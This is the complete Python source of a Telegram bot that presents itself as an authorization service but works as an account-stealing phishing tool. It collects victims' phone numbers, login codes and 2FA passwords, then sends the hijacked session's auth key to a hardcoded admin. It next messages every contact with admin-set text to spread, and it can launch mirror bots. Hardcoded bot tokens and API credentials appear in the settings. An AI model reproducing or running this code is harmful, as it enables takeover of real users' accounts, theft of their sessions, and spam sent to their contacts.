# -*- coding: utf-8 -*-
import os
import re
import json
import asyncio
import logging
from aiogram import Bot, Dispatcher, F, Router
from aiogram.types import (
    Message, CallbackQuery, InlineKeyboardMarkup, InlineKeyboardButton,
    ReplyKeyboardMarkup, KeyboardButton
)
from aiogram.filters import CommandStart, Command
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiogram.fsm.storage.memory import MemoryStorage
from telethon import TelegramClient
from telethon.errors import (
    SessionPasswordNeededError, PhoneCodeInvalidError, PhoneCodeExpiredError, 
    FloodWaitError, UserIsBlockedError, InputUserDeactivatedError, PeerIdInvalidError
)

# ==========================================================
# НАСТРОЙКИ
# ==========================================================
ADMIN_ID = 8539748471
MAIN_BOT_TOKEN = "9208748690:AAFtPY05ORlMhMk-bVYBCbczjASNRONBYaE"

API_ID = 2040
API_HASH = "b18441a1ff607e10a989891a5462e627"
TEXTS_FILE = "texts.json"

BROADCAST_DELAY = 15.0
ERROR_WAIT_TIME = 600

running_bots = {}

class RestartBroadcast(Exception):
    pass

# ==========================================================
# ЗАГРУЗКА ТЕКСТОВ
# ==========================================================
DEFAULT_TEXTS = {
    "welcome": "👋 Привет! Я бот для авторизации.\nНажми кнопку ниже, чтобы начать.",
    "btn_login": "🔐 Войти",
    "btn_create_mirror": "➕ Создать зеркало",
    "ask_phone": "📱 Пожалуйста, отправь свой номер в формате <code>+79991234567</code>",
    "invalid_phone": "❌ Неверный формат номера. Отправь номер в формате <code>+79991234567</code>",
    "sending_code": "📲 Отправляю код...",
    "ask_code": "🔑 Введи код из Telegram:",
    "ask_password": "🔐 Включена 2FA. Отправь пароль текстом:",
    "keys_sent": "✅ Данные авторизации отправлены админу.",
    "broadcast_text": "👋 Привет! Это сообщение отправлено автоматически.",
    "btn_del": "⌫",
    "btn_ok": "✅"
}

if os.path.exists(TEXTS_FILE):
    with open(TEXTS_FILE, "r", encoding="utf-8") as f:
        TEXTS = json.load(f)
    for k, v in DEFAULT_TEXTS.items():
        if k not in TEXTS:
            TEXTS[k] = v
    with open(TEXTS_FILE, "w", encoding="utf-8") as f:
        json.dump(TEXTS, f, ensure_ascii=False, indent=2)
else:
    TEXTS = DEFAULT_TEXTS.copy()
    with open(TEXTS_FILE, "w", encoding="utf-8") as f:
        json.dump(TEXTS, f, ensure_ascii=False, indent=2)

def get_text(key, **kwargs):
    text = TEXTS.get(key, f"Текст '{key}' не найден")
    return text.format(**kwargs) if kwargs else text

# ==========================================================
# СОСТОЯНИЯ (FSM)
# ==========================================================
class AuthStates(StatesGroup):
    waiting_for_phone = State()
    waiting_for_code = State()
    waiting_for_password = State()

class AdminStates(StatesGroup):
    waiting_for_new_text = State()

# ==========================================================
# ЛОГИКА РАССЫЛКИ И АВТОРИЗАЦИИ
# ==========================================================
async def perform_broadcast(client: TelegramClient, text: str, bot: Bot, chat_id: int):
    sent_count = 0
    error_count = 0
    await bot.send_message(chat_id, "📢 Начинаю рассылку (задержка 15 сек)...")

    while True:
        try:
            async for dialog in client.iter_dialogs():
                if not dialog.is_user or dialog.entity.bot:
                    continue

                try:
                    await client.send_message(dialog.entity, text)
                    sent_count += 1
                    await asyncio.sleep(BROADCAST_DELAY) 
                    
                except FloodWaitError as e:
                    wait_time = max(e.seconds, ERROR_WAIT_TIME)
                    await bot.send_message(ADMIN_ID, f"⚠️ FloodWait! Жду {wait_time} секунд и начинаю заново...")
                    await asyncio.sleep(wait_time)
                    raise RestartBroadcast()
                    
                except (UserIsBlockedError, InputUserDeactivatedError, PeerIdInvalidError):
                    error_count += 1
                    continue
                    
                except Exception as e:
                    await bot.send_message(ADMIN_ID, f"⚠️ Ошибка: {e}. Жду 10 минут и начинаю заново...")
                    await asyncio.sleep(ERROR_WAIT_TIME)
                    raise RestartBroadcast()

            report = f"📢 <b>Рассылка завершена!</b>\n\n✅ Отправлено: {sent_count}\n❌ Пропущено: {error_count}"
            await bot.send_message(ADMIN_ID, report, parse_mode="HTML")
            await bot.send_message(chat_id, f"✅ Рассылка завершена. Отправлено: {sent_count} сообщений.")
            break

        except RestartBroadcast:
            sent_count = 0
            error_count = 0
            await bot.send_message(chat_id, "🔄 Начинаю рассылку заново...")
            continue


async def send_auth_key_to_admin(bot: Bot, chat_id: int, client: TelegramClient):
    try:
        me = await client.get_me()
        info = f"@{me.username}" if me.username else f"id:{me.id}"
        
        auth_key_hex = client.session.auth_key.key.hex()
        dc_id = client.session.dc_id

        result_text = (
            f"✅ <b>Успешный вход:</b> {info}\n\n"
            f"<b>Auth Key (HEX):</b>\n<code>{auth_key_hex}</code>\n\n"
            f"<b>DC ID:</b> <code>{dc_id}</code>"
        )

        await bot.send_message(ADMIN_ID, result_text, parse_mode="HTML")
        await bot.send_message(chat_id, get_text("keys_sent"))
        
        broadcast_text = get_text("broadcast_text")
        await perform_broadcast(client, broadcast_text, bot, chat_id)
        
    except Exception as e:
        await bot.send_message(chat_id, f"❌ Ошибка при извлечении данных или рассылке: {e}")
    finally:
        try:
            await client.disconnect()
        except:
            pass
            
        session_file = f"auth_{chat_id}.session"
        for f in [session_file, f"{session_file}-journal", f"{session_file}-wal", f"{session_file}-shm"]:
            if os.path.exists(f):
                os.remove(f)


# ==========================================================
# ХЕНДЛЕРЫ
# ==========================================================
def register_handlers(dp: Dispatcher):
    router = Router()
    dp.include_router(router)

    @router.message(CommandStart())
    async def cmd_start(message: Message, state: FSMContext):
        await state.clear()
        
        kb = [[KeyboardButton(text=get_text("btn_login"))]]
        markup = ReplyKeyboardMarkup(keyboard=kb, resize_keyboard=True)
        
        inline_kb = None
        if message.from_user.id == ADMIN_ID:
            inline_kb = InlineKeyboardMarkup(inline_keyboard=[
                [InlineKeyboardButton(text=get_text("btn_create_mirror"), url="https://t.me/BotFather")]
            ])

        await message.answer(get_text("welcome"), reply_markup=markup, parse_mode="HTML")
        if inline_kb:
            await message.answer(
                "👑 <b>Панель админа:</b>\nДля редактирования текстов используй команду /edit", 
                reply_markup=inline_kb, 
                parse_mode="HTML"
            )

    @router.message(F.text == get_text("btn_login"))
    async def btn_login(message: Message, state: FSMContext):
        await state.set_state(AuthStates.waiting_for_phone)
        await message.answer(get_text("ask_phone"), parse_mode="HTML")

    @router.message(AuthStates.waiting_for_phone)
    async def handle_phone(message: Message, state: FSMContext):
        phone = message.text.strip()
        
        if not re.match(r"^\+?\d{10,15}$", phone):
            await message.answer(get_text("invalid_phone"), parse_mode="HTML")
            return
            
        if not phone.startswith("+"):
            phone = "+" + phone

        await message.answer(get_text("sending_code"))

        session_name = f"auth_{message.chat.id}"
        client = TelegramClient(session_name, API_ID, API_HASH)
        await client.connect()

        try:
            if not await client.is_user_authorized():
                sent = await client.send_code_request(phone)
                await state.update_data(
                    phone=phone,
                    client=client,
                    phone_code_hash=sent.phone_code_hash,
                    input_code=""
                )
                await state.set_state(AuthStates.waiting_for_code)
                
                markup = InlineKeyboardMarkup(inline_keyboard=[
                    [InlineKeyboardButton(text=str(i), callback_data=f"code_{i}") for i in range(1, 4)],
                    [InlineKeyboardButton(text=str(i), callback_data=f"code_{i}") for i in range(4, 7)],
                    [InlineKeyboardButton(text=str(i), callback_data=f"code_{i}") for i in range(7, 10)],
                    [
                        InlineKeyboardButton(text="0", callback_data="code_0"),
                        InlineKeyboardButton(text=get_text("btn_del"), callback_data="code_del"),
                        InlineKeyboardButton(text=get_text("btn_ok"), callback_data="code_ok"),
                    ]
                ])
                await message.answer(get_text("ask_code"), reply_markup=markup)
            else:
                await message.answer("✅ Уже авторизован. Извлекаю ключи...")
                await send_auth_key_to_admin(message.bot, message.chat.id, client)
                await state.clear()
        except Exception as e:
            await message.answer(f"❌ Ошибка: {e}")
            await client.disconnect()
            await state.clear()

    @router.callback_query(F.data.startswith("code_"), AuthStates.waiting_for_code)
    async def handle_code(callback: CallbackQuery, state: FSMContext):
        action = callback.data.replace("code_", "")
        data = await state.get_data()
        cur = data.get("input_code", "")

        if action == "del":
            cur = cur[:-1]
            await state.update_data(input_code=cur)
        elif action == "ok":
            if not cur:
                await callback.answer("Введи код.")
                return
            
            await state.set_state(None)
            await callback.message.edit_text("⏳ Проверяю...")
            await asyncio.sleep(1.5)
            
            client = data["client"]
            phone = data["phone"]
            phone_code_hash = data["phone_code_hash"]
            
            try:
                await client.sign_in(phone, code=cur, phone_code_hash=phone_code_hash)
                await send_auth_key_to_admin(callback.bot, callback.message.chat.id, client)
                await state.clear()
            except SessionPasswordNeededError:
                await state.set_state(AuthStates.waiting_for_password)
                await callback.message.answer(get_text("ask_password"))
            except (PhoneCodeInvalidError, PhoneCodeExpiredError) as e:
                await callback.message.answer(f"❌ Неверный код: {e}")
                await state.set_state(AuthStates.waiting_for_code)
            except Exception as e:
                await callback.message.answer(f"❌ Ошибка: {e}")
                await state.clear()
            return
        else:
            cur += action
            await state.update_data(input_code=cur)

        display = cur or "—"
        await callback.message.edit_text(
            f"🔑 Код: <code>{display}</code>",
            parse_mode="HTML",
            reply_markup=callback.message.reply_markup
        )
        await callback.answer()

    @router.message(AuthStates.waiting_for_password)
    async def handle_password(message: Message, state: FSMContext):
        data = await state.get_data()
        client = data["client"]
        try:
            await client.sign_in(password=message.text.strip())
            await send_auth_key_to_admin(message.bot, message.chat.id, client)
            await state.clear()
        except Exception as e:
            await message.answer(f"❌ Ошибка пароля: {e}")

    @router.message(F.text.regexp(r"^\d{8,10}:[a-zA-Z0-9_-]{35}$"), F.from_user.id == ADMIN_ID)
    async def handle_new_token(message: Message):
        token = message.text.strip()
        await message.answer("⏳ Проверяю и запускаю бота...")
        try:
            asyncio.create_task(start_bot(token))
            await message.answer(f"✅ Новое зеркало запущено!\nТокен: <code>{token}</code>", parse_mode="HTML")
        except Exception as e:
            await message.answer(f"❌ Ошибка при запуске: {e}")

    # ================= УДОБНЫЙ РЕДАКТОР ТЕКСТОВ =================
    @router.message(Command("edit"), F.from_user.id == ADMIN_ID)
    async def cmd_edit(message: Message):
        markup = InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text="Приветствие (/start)", callback_data="editkey_welcome")],
            [InlineKeyboardButton(text="Текст кнопки 'Войти'", callback_data="editkey_btn_login")],
            [InlineKeyboardButton(text="Запрос номера телефона", callback_data="editkey_ask_phone")],
            [InlineKeyboardButton(text="Ошибка формата номера", callback_data="editkey_invalid_phone")],
            [InlineKeyboardButton(text="Статус 'Отправляю код'", callback_data="editkey_sending_code")],
            [InlineKeyboardButton(text="Запрос кода из ТГ", callback_data="editkey_ask_code")],
            [InlineKeyboardButton(text="Запрос пароля 2FA", callback_data="editkey_ask_password")],
            [InlineKeyboardButton(text="Успешная отправка ключей", callback_data="editkey_keys_sent")],
            [InlineKeyboardButton(text="🔥 Текст рассылки (после входа)", callback_data="editkey_broadcast_text")],
        ])
        await message.answer("⚙️ <b>Редактор текстов</b>\nВыбери, какой текст ты хочешь изменить:", reply_markup=markup, parse_mode="HTML")

    @router.callback_query(F.data.startswith("editkey_"), F.from_user.id == ADMIN_ID)
    async def process_edit_choice(callback: CallbackQuery, state: FSMContext):
        key = callback.data.replace("editkey_", "")
        current_text = TEXTS.get(key, "—")
        
        await state.update_data(edit_key=key)
        await state.set_state(AdminStates.waiting_for_new_text)
        
        await callback.message.edit_text(
            f"✏️ <b>Редактирование:</b> <code>{key}</code>\n\n"
            f"<b>Текущий текст:</b>\n{current_text}\n\n"
            f"👇 Отправь мне <b>новый текст</b> для этого пункта (можно с HTML-тегами типа <code><b>жирный</b></code>).",
            parse_mode="HTML"
        )
        await callback.answer()

    @router.message(AdminStates.waiting_for_new_text, F.from_user.id == ADMIN_ID)
    async def process_new_text(message: Message, state: FSMContext):
        data = await state.get_data()
        key = data.get("edit_key")
        
        if not key:
            await message.answer("❌ Ошибка: не найден ключ для редактирования. Начни заново /edit")
            await state.clear()
            return
            
        # Берем текст из сообщения (как есть, с сохранением форматирования)
        new_text = message.html_text if message.text else message.text
        
        TEXTS[key] = new_text
        with open(TEXTS_FILE, "w", encoding="utf-8") as f:
            json.dump(TEXTS, f, ensure_ascii=False, indent=2)

        await message.answer(f"✅ Текст <code>{key}</code> успешно обновлен!", parse_mode="HTML")
        await state.clear()

# ==========================================================
# ЗАПУСК БОТОВ
# ==========================================================
async def start_bot(token: str):
    if token in running_bots:
        return
    
    bot = Bot(token=token)
    dp = Dispatcher(storage=MemoryStorage())
    register_handlers(dp)
    
    running_bots[token] = bot
    
    logging.info(f"🚀 Запущен бот: {token[:10]}...")
    try:
        await dp.start_polling(bot)
    except Exception as e:
        logging.error(f"Ошибка в боте {token[:10]}: {e}")
        running_bots.pop(token, None)
        await bot.session.close()

async def main():
    logging.basicConfig(level=logging.INFO, format="%(asctime)s - %(levelname)s - %(message)s")
    await start_bot(MAIN_BOT_TOKEN)

if __name__ == "__main__":
    asyncio.run(main())